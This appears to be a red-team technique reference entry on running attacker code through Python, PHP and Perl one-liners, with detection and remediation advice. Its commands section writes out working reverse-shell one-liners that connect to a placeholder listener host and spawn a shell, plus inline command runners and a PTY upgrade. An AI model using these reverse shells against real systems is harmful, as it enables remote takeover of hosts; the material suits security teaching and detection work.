---
id: EXE-INLINE-INTERP
title: "Inline Interpreter Execution (Python / PHP / Perl One-Liners)"
category: execution
attack: ["T1059", "T1059.006"]
platforms: ["linux", "macos", "windows"]
tags: ["interpreter", "reverse-shell", "fileless", "lotl"]
tools: ["python", "php", "perl", "netcat", "pty"]
risk: medium
---
# Inline Interpreter Execution (Python / PHP / Perl One-Liners)

> **ATT&CK:** T1059, T1059.006 · **Category:** Execution · **Platforms:** linux, macos, windows · **OPSEC risk:** medium

## Overview

General-purpose interpreters (Python, PHP, Perl and similar) are usually present on target hosts and can run attacker code directly from a one-liner, with nothing written to disk. On engagements they are used to execute a single command, spawn a reverse shell, or upgrade a dumb shell to a full PTY after an initial foothold. Because the interpreters are legitimate, signed and expected software, this is a classic living-off-the-land execution primitive mapped to T1059.

## Commands

```bash
# Minimal Python one-liner to run a single OS command inline without dropping a script to disk.
python3 -c 'import os;os.system("<COMMAND>")'
# Interactive Python reverse shell with a PTY; catch it with a listener on <LHOST>:<LPORT>.
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<LHOST>",<LPORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];import pty;pty.spawn("/bin/bash")'
# PHP CLI (-r) reverse shell one-liner, useful after gaining code execution on a LAMP host.
php -r '$sock=fsockopen("<LHOST>",<LPORT>);exec("/bin/sh -i <&3 >&3 2>&3");'
# Run a single command through the PHP interpreter; also reachable via disable_functions-bypass gadgets on locked-down hosts.
php -r 'system("<COMMAND>");'
# Perl reverse shell one-liner; Perl ships by default on most Linux/Unix systems and many network appliances.
perl -e 'use Socket;$i="<LHOST>";$p=<LPORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
# Upgrade a limited shell to a pseudo-TTY after a foothold (follow with 'stty raw -echo' locally for full interactivity).
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

## Detection & OPSEC

On Linux, auditd execve rules capture interpreter invocations with full argv (alert on python/php/perl with -c/-e/-r combined with socket, os.system, fsockopen or exec strings), and EDR flags interpreters spawning /bin/sh or opening outbound sockets. On Windows, Sysmon Event ID 1 and Security 4688 (with command-line auditing enabled) show python.exe/php.exe with -c and suspicious arguments, while Sysmon Event ID 3 records the egress connection for reverse-shell variants. These are NOISY on the command line: the one-liners are self-describing, and a service/web account spawning an interpreter that spawns a shell (e.g. www-data -> python -> bash) plus egress to an uncommon host/port is a very high-fidelity chain. Blending requires matching expected interpreter usage and egress destinations.

## Remediation

Remove interpreters that are not required from servers (especially web/DMZ hosts) and enforce application control (AppLocker/WDAC on Windows; restricted shells and noexec mounts on Linux). On PHP web servers set 'disable_functions = exec,system,shell_exec,passthru,popen,proc_open' and an 'open_basedir' in php.ini. Run services as least-privileged non-login accounts, apply strict egress filtering so a compromised host cannot reach arbitrary Internet hosts/ports, and deploy EDR/auditd rules that alert when an interpreter spawns a shell or opens a network socket.

## References

- https://attack.mitre.org/techniques/T1059/006/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md
- https://book.hacktricks.xyz/generic-methodologies-and-resources/shells/linux

